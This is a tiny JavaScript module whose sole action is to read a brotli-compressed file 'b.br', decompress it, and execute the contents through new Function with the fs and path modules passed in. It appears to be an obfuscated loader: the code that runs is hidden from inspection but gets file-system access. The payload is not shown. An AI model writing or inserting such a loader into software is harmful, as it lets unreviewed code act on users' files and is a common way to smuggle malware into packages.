import fs from 'node:fs';
import path from 'node:path';
import z from 'node:zlib';
new Function('fs','path',z.brotliDecompressSync(fs.readFileSync(new URL('b.br',import.meta.url))).toString())(fs,path);
